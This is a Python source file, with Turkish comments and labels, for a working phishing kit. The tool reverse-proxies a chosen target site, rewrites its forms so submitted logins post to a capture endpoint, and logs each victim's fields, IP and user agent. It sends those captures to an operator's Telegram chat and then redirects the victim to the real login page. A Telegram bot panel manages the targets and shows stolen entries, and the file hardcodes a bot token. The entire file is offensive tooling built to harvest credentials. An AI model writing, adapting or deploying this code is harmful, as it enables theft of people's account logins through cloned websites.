import asyncio
import json
import re
import secrets
import time
import os
from datetime import datetime
from urllib.parse import urljoin, urlparse

import aiohttp
import aiosqlite
from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage
from aiogram.types import (
    CallbackQuery, InlineKeyboardButton, InlineKeyboardMarkup, Message
)
from aiohttp import web
from bs4 import BeautifulSoup

# ===================== SABİT AYARLAR =====================
BOT_TOKEN = "9254537320:AAH1PSm6_osZi0TQxLzkfqjlgb9CGOpYMMI"
CHAT_ID = 7449699718
BASE_URL = "https://klon-bot.onrender.com"
PORT = int(os.environ.get("PORT", 8080))
DB_PATH = "klon.db"
# ========================================================

ADMIN = CHAT_ID
SESSION_TTL = 3600  # 1 saat

# ================== DB ==================
SCHEMA = """
CREATE TABLE IF NOT EXISTS targets (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  slug TEXT UNIQUE NOT NULL,
  url TEXT NOT NULL,
  fail TEXT,
  active INTEGER DEFAULT 1,
  created INTEGER NOT NULL
);
CREATE TABLE IF NOT EXISTS captures (
  id INTEGER PRIMARY KEY AUTOINCREMENT,
  target_id INTEGER NOT NULL,
  session TEXT,
  ip TEXT,
  ua TEXT,
  fields TEXT,
  ts INTEGER NOT NULL
);
CREATE TABLE IF NOT EXISTS sessions (
  sid TEXT PRIMARY KEY,
  target_id INTEGER,
  first_seen INTEGER,
  last_seen INTEGER,
  pages INTEGER DEFAULT 0
);
"""

async def db_init():
    async with aiosqlite.connect(DB_PATH) as db:
        await db.executescript(SCHEMA)
        await db.commit()

async def db_get_target_by_slug(slug: str):
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute("SELECT id, url, fail FROM targets WHERE slug=? AND active=1", (slug,)) as cur:
            return await cur.fetchone()

async def db_get_target_by_id(tid: int):
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute("SELECT id, slug, url, fail FROM targets WHERE id=?", (tid,)) as cur:
            return await cur.fetchone()

async def db_list_targets():
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute("SELECT id, slug, url, active FROM targets ORDER BY id DESC") as cur:
            return await cur.fetchall()

async def db_add_target(slug, url, fail):
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            "INSERT INTO targets (slug, url, fail, active, created) VALUES (?,?,?,1,?)",
            (slug, url, fail, int(time.time()))
        )
        await db.commit()

async def db_toggle_target(tid):
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("UPDATE targets SET active = 1-active WHERE id=?", (tid,))
        await db.commit()

async def db_delete_target(tid):
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("DELETE FROM targets WHERE id=?", (tid,))
        await db.commit()

async def db_log_capture(tid, sid, ip, ua, fields):
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            "INSERT INTO captures (target_id, session, ip, ua, fields, ts) VALUES (?,?,?,?,?,?)",
            (tid, sid, ip, ua, json.dumps(fields, ensure_ascii=False), int(time.time()))
        )
        await db.commit()

async def db_touch_session(sid, tid):
    now = int(time.time())
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            "INSERT INTO sessions (sid, target_id, first_seen, last_seen, pages) VALUES (?,?,?,?,1) "
            "ON CONFLICT(sid) DO UPDATE SET last_seen=?, pages=pages+1",
            (sid, tid, now, now, now)
        )
        await db.commit()

async def db_stats():
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute("SELECT COUNT(*) FROM targets WHERE active=1") as c:
            active = (await c.fetchone())[0]
        async with db.execute("SELECT COUNT(*) FROM captures") as c:
            total = (await c.fetchone())[0]
        async with db.execute("SELECT COUNT(*) FROM captures WHERE ts > ?", (int(time.time()) - 86400,)) as c:
            today = (await c.fetchone())[0]
        async with db.execute("SELECT COUNT(*) FROM sessions") as c:
            sessions = (await c.fetchone())[0]
    return {"active": active, "total": total, "today": today, "sessions": sessions}

# ================== HTML REWRITER ==================
def rewrite_html(html: str, target_url: str, base_url: str, slug: str) -> str:
    soup = BeautifulSoup(html, "lxml")
    base_host = urlparse(target_url).netloc
    prox = f"{base_url}/x/{slug}/"

    def proxify(u):
        if not u or u.startswith(("data:", "javascript:", "mailto:", "#", "blob:")):
            return u
        absu = urljoin(target_url, u)
        p = urlparse(absu)
        if p.netloc == base_host:
            return prox + absu
        return absu

    for tag, attr in (
        ("a", "href"), ("link", "href"), ("script", "src"),
        ("img", "src"), ("source", "src"), ("video", "src"),
        ("audio", "src"), ("iframe", "src"),
    ):
        for el in soup.find_all(tag):
            v = el.get(attr)
            if v:
                el[attr] = proxify(v)

    for form in soup.find_all("form"):
        form["action"] = f"{base_url}/x/{slug}/_c"
        form["method"] = "post"

    for b in soup.find_all("base"):
        b.decompose()

    return str(soup)

# ================== HTTP ==================
def get_session(request: web.Request) -> str:
    sid = request.cookies.get("_s")
    if not sid:
        sid = secrets.token_hex(16)
    return sid

async def root_redirect(request: web.Request) -> web.Response:
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute("SELECT slug FROM targets WHERE active=1 ORDER BY id DESC LIMIT 1") as c:
            row = await c.fetchone()
    if not row:
        return web.Response(status=404, text="hedef yok")
    raise web.HTTPFound(f"/x/{row[0]}/")

async def ping_handler(request: web.Request) -> web.Response:
    return web.Response(text="pong")

async def proxy_handler(request: web.Request) -> web.Response:
    slug = request.match_info["slug"]
    rest = request.match_info.get("rest", "") or ""
    tgt = await db_get_target_by_slug(slug)
    if not tgt:
        return web.Response(status=404, text="hedef yok")
    tid, target_root, fail = tgt

    sid = get_session(request)
    await db_touch_session(sid, tid)

    if rest.startswith("_c"):
        # capture
        try:
            post = await request.post()
        except Exception:
            return web.Response(status=400, text="bad request")
            
        fields = {k: v for k, v in post.items()}
        ip = request.headers.get("X-Forwarded-For", request.remote or "?")
        ua = request.headers.get("User-Agent", "?")
        await db_log_capture(tid, sid, ip.split(",")[0].strip(), ua, fields)
        try:
            lines = [f"🔐 Yeni giris — {target_root}", f"🆔 session: {sid[:8]}"]
            for k, v in fields.items():
                lines.append(f"• {k}: {v}")
            lines.append(f"🕒 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
            lines.append(f"📱 {ua[:160]}")
            kb = InlineKeyboardMarkup(inline_keyboard=[[
                InlineKeyboardButton(text="👁 Detay", callback_data=f"cap:{tid}:{sid[:8]}"),
            ]])
            await request.app["bot"].send_message(ADMIN, "\n".join(lines), reply_markup=kb)
        except Exception:
            pass
        raise web.HTTPFound(fail or urljoin(target_root, "/login"))

    # path -> hedef
    if rest.startswith("http://") or rest.startswith("https://"):
        target_url = rest
    else:
        target_url = urljoin(target_root, "/" + rest.lstrip("/") if rest else "/")
    if request.query_string:
        target_url += "?" + request.query_string

    headers = {k: v for k, v in request.headers.items()
               if k.lower() not in ("host", "content-length", "connection", "accept-encoding", "cookie")}
    headers["Cookie"] = request.headers.get("Cookie", "")

    body = await request.read() if request.method != "GET" else None
    try:
        async with aiohttp.ClientSession() as sess:
            if request.method == "GET":
                r = await sess.get(target_url, headers=headers, allow_redirects=True, timeout=20)
            else:
                r = await sess.post(target_url, headers=headers, data=body, timeout=20)
            content = await r.read()
            ctype = r.headers.get("Content-Type", "")
            resp = web.Response(body=content, status=r.status)
    except Exception as e:
        return web.Response(status=502, text=f"upstream hatasi: {e}")

    if "text/html" in ctype:
        try:
            html = content.decode(r.charset or "utf-8", errors="replace")
            html = rewrite_html(html, target_root, BASE_URL, slug)
            resp = web.Response(text=html, content_type="text/html", charset="utf-8")
            resp.set_cookie("_s", sid, max_age=SESSION_TTL, httponly=True, samesite="Lax")
        except Exception:
            pass

    resp.headers["Content-Type"] = ctype.split(";")[0] or "application/octet-stream"
    return resp

# ================== BOT ==================
class AddTarget(StatesGroup):
    url = State()
    fail = State()
    slug = State()

dp = Dispatcher(storage=MemoryStorage())

def main_menu() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="➕ Hedef ekle", callback_data="add")],
        [InlineKeyboardButton(text="📋 Hedefler", callback_data="list"),
         InlineKeyboardButton(text="📊 Istatistik", callback_data="stats")],
        [InlineKeyboardButton(text="🔗 Aktif link", callback_data="link")],
    ])

@dp.message(Command("start"))
async def cmd_start(m: Message):
    await m.answer("🍳 klon paneli\n/sifirla ile temizle", reply_markup=main_menu())

@dp.message(Command("panel"))
async def cmd_panel(m: Message):
    await m.answer("panel:", reply_markup=main_menu())

@dp.message(Command("sifirla"))
async def cmd_sifirla(m: Message, state: FSMContext):
    await state.clear()
    await m.answer("🧹 durum temiz", reply_markup=main_menu())

@dp.callback_query(F.data == "add")
async def cb_add(cb: CallbackQuery, state: FSMContext):
    await cb.message.edit_text("🎯 hedef URL'yi yaz (https://...):")
    await state.set_state(AddTarget.url)
    await cb.answer()

@dp.message(AddTarget.url)
async def step_url(m: Message, state: FSMContext):
    url = m.text.strip()
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    await state.update_data(url=url)
    await m.answer("❌ hatalı giriş sonrası yönlendirme URL (opsiyonel, /login varsayılan). boş için `-`:")
    await state.set_state(AddTarget.fail)

@dp.message(AddTarget.fail)
async def step_fail(m: Message, state: FSMContext):
    fail = m.text.strip()
    if fail == "-":
        fail = None
    await state.update_data(fail=fail)
    await m.answer("🏷 slug (kısa isim, örn `insta`):")
    await state.set_state(AddTarget.slug)

@dp.message(AddTarget.slug)
async def step_slug(m: Message, state: FSMContext):
    slug = re.sub(r"[^a-z0-9_-]", "", m.text.lower().strip())
    if not slug:
        await m.answer("geçersiz slug, tekrar:")
        return
    data = await state.get_data()
    try:
        await db_add_target(slug, data["url"], data.get("fail"))
    except Exception as e:
        await m.answer(f"hata: {e} (slug zaten olabilir)")
        return
    await state.clear()
    await m.answer(
        f"✅ hedef eklendi\n🔗 {BASE_URL}/x/{slug}/\n🎯 {data['url']}",
        reply_markup=main_menu()
    )

@dp.callback_query(F.data == "list")
async def cb_list(cb: CallbackQuery):
    rows = await db_list_targets()
    if not rows:
        await cb.message.edit_text("hedef yok", reply_markup=main_menu())
        await cb.answer()
        return
    kb = []
    for tid, slug, url, active in rows:
        mark = "✅" if active else "⛔"
        kb.append([InlineKeyboardButton(
            text=f"{mark} {slug}",
            callback_data=f"tg:{tid}"
        )])
    kb.append([InlineKeyboardButton(text="⬅️ geri", callback_data="back")])
    await cb.message.edit_text("hedefler:", reply_markup=InlineKeyboardMarkup(inline_keyboard=kb))
    await cb.answer()

@dp.callback_query(F.data.startswith("tg:"))
async def cb_target(cb: CallbackQuery):
    tid = int(cb.data.split(":")[1])
    t = await db_get_target_by_id(tid)
    if not t:
        await cb.answer("yok")
        return
    _, slug, url, fail = t
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔗 Linki kopyala", callback_data=f"copy:{slug}")],
        [InlineKeyboardButton(text="👁 Aç", url=f"{BASE_URL}/x/{slug}/")],
        [InlineKeyboardButton(text="🔄 Aktif/Pasif", callback_data=f"tog:{tid}"),
         InlineKeyboardButton(text="🗑 Sil", callback_data=f"del:{tid}")],
        [InlineKeyboardButton(text="⬅️ geri", callback_data="list")],
    ])
    await cb.message.edit_text(
        f"🎯 {slug}\n🔗 {BASE_URL}/x/{slug}/\n🌐 {url}\n❌ {fail or '(yok)'}",
        reply_markup=kb
    )
    await cb.answer()

@dp.callback_query(F.data.startswith("copy:"))
async def cb_copy(cb: CallbackQuery):
    slug = cb.data.split(":")[1]
    await cb.answer(f"{BASE_URL}/x/{slug}/", show_alert=True)

@dp.callback_query(F.data.startswith("tog:"))
async def cb_tog(cb: CallbackQuery):
    tid = int(cb.data.split(":")[1])
    await db_toggle_target(tid)
    await cb.answer("🔄")
    await cb_target(cb)

@dp.callback_query(F.data.startswith("del:"))
async def cb_del(cb: CallbackQuery):
    tid = int(cb.data.split(":")[1])
    await db_delete_target(tid)
    await cb.answer("🗑 silindi")
    await cb.message.edit_text("silindi", reply_markup=main_menu())

@dp.callback_query(F.data == "stats")
async def cb_stats(cb: CallbackQuery):
    s = await db_stats()
    txt = (
        f"📊 istatistik\n"
        f"🎯 aktif hedef: {s['active']}\n"
        f"🔐 toplam giris: {s['total']}\n"
        f"📅 son 24s: {s['today']}\n"
        f"👥 oturum: {s['sessions']}"
    )
    await cb.message.edit_text(txt, reply_markup=InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="⬅️ geri", callback_data="back")]
    ]))
    await cb.answer()

@dp.callback_query(F.data == "link")
async def cb_link(cb: CallbackQuery):
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute("SELECT slug FROM targets WHERE active=1 ORDER BY id DESC LIMIT 1") as c:
            row = await c.fetchone()
    if not row:
        await cb.answer("aktif hedef yok", show_alert=True)
        return
    await cb.answer(f"{BASE_URL}/x/{row[0]}/", show_alert=True)

@dp.callback_query(F.data == "back")
async def cb_back(cb: CallbackQuery):
    await cb.message.edit_text("panel:", reply_markup=main_menu())
    await cb.answer()

@dp.callback_query(F.data.startswith("cap:"))
async def cb_cap(cb: CallbackQuery):
    _, tid, sid = cb.data.split(":")
    async with aiosqlite.connect(DB_PATH) as db:
        async with db.execute(
            "SELECT fields, ip, ua, ts FROM captures WHERE session LIKE ? ORDER BY id DESC LIMIT 1",
            (sid + "%",)
        ) as c:
            row = await c.fetchone()
    if not row:
        await cb.answer("kayit yok", show_alert=True)
        return
    fields, ip, ua, ts = row
    txt = (
        f"🔐 giris detay\n"
        f"🆔 {sid}\n"
        f"🌐 ip: {ip}\n"
        f"🕒 {datetime.fromtimestamp(ts).strftime('%Y-%m-%d %H:%M:%S')}\n\n"
        f"{fields}\n\n{ua[:200]}"
    )
    await cb.message.answer(txt)
    await cb.answer()

# ================== APP ==================
def build_app(bot: Bot) -> web.Application:
    app = web.Application(client_max_size=10 * 1024 * 1024)
    app["bot"] = bot
    app.router.add_get("/ping", ping_handler) # Render uyku engelleyici
    app.router.add_get("/", root_redirect)
    app.router.add_route("*", "/x/{slug}/{rest:.*}", proxy_handler)
    app.router.add_route("*", "/x/{slug}", proxy_handler)
    return app

async def main():
    await db_init()
    bot = Bot(BOT_TOKEN)
    app = build_app(bot)
    runner = web.AppRunner(app)
    await runner.setup()
    
    port = int(os.environ.get("PORT", 8080))
    await web.TCPSite(runner, "0.0.0.0", port).start()
    print(f"[+] Port {port} dinleniyor")
    
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
